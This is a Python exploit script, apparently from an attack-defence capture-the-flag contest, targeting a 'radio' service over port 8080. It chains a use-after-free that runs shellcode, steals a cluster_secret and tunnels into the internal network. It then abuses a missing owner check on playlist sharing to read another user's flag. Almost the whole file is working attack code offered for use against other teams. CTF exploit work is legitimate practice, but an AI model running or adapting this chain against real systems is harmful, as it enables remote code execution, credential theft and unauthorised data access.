#!/usr/bin/env python3
"""End-to-end v2 exploit with combat flag read (no docker logs).

Chain:
  1. Front v2 UAF (SessionCache::retarget) -> shellcode in-process -> steal
     cluster_secret and expose a TCP tunnel to the internal network.
  2. SHARE_PLAYLIST (no owner check) grants the victim's playlist to the
     attacker's uid; VIEW_PLAYLIST then returns its description (the flag).

All RPC goes through the Front RCE tunnel, so it works against a remote team
whose internal network is not reachable: only the public 8080 is used.

Usage:
  RADIO_HOST=<team-ip> RADIO_PORT=8080 python3 run_v2.py
  ATTACK_DATA='{"vuln":1,"username":"u_...","playlist_id":N}' \
    RADIO_HOST=<team-ip> RADIO_PORT=8080 python3 run_v2.py
Without ATTACK_DATA the script plants its own victim playlist with a random
flag and proves it can steal it.
"""
import json, os, random, socket, string, struct, sys, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import requests
import front_inprocess as R
import v2_inprocess as v2
import v2_playlist_share as share

HOST = os.environ.get("RADIO_HOST", "127.0.0.1")
PORT = int(os.environ.get("RADIO_PORT", "8080"))
BASE = "http://%s:%d" % (HOST, PORT)


def _recvn(s, n, t=8):
    s.settimeout(t); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            raise RuntimeError("connection closed")
        b += c
    return b


def _new_user(prefix):
    suff = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
    u, p = "%s_%s" % (prefix, suff), "pw_" + suff
    s = requests.Session()
    s.post(BASE + "/register", json={"username": u, "password": p}, timeout=8)
    r = s.post(BASE + "/login", json={"username": u, "password": p}, timeout=8)
    return s, u, r.json()["user_id"], s.cookies.get("session")


def main():
    loc = json.loads(os.environ["ATTACK_DATA"]) if os.environ.get("ATTACK_DATA") else None

    asess, au, auid, atok = _new_user("atk")
    flag = None
    if loc:
        pid = loc["playlist_id"]
    else:
        flag = "".join(random.choices(string.ascii_uppercase + string.digits, k=31)) + "="
        vsess, vu, _, _ = _new_user("victim")
        r = vsess.post(BASE + "/playlists", json={"title": "victim", "description": flag}, timeout=8)
        pid = r.json()["playlist_id"]
        print("[*] victim playlist_id=%d flag=%s" % (pid, flag))

    v = v2.V2(HOST, PORT)
    t = v.run(v2.SC2)                       # Front UAF RCE -> secret + tunnel
    secret = v.secret
    print("[*] stolen cluster_secret:", secret.decode(errors="replace"))

    pip = R.service_ip(2, "playlist")       # org-side discovery; the tunnel does the connect
    t.settimeout(8)
    t.sendall(socket.inet_aton(pip) + struct.pack("!H", 9003))
    st = _recvn(t, 1)
    if st != b"\x00":
        raise RuntimeError("tunnel connect to playlist failed: %r" % st)

    desc = share.steal_over(t, secret, auid, atok, pid)
    print("[+] STOLEN FLAG:", desc.decode(errors="replace"))
    if flag:
        assert flag.encode() in desc, "flag not stolen"
        print("[+] OK")


if __name__ == "__main__":
    main()
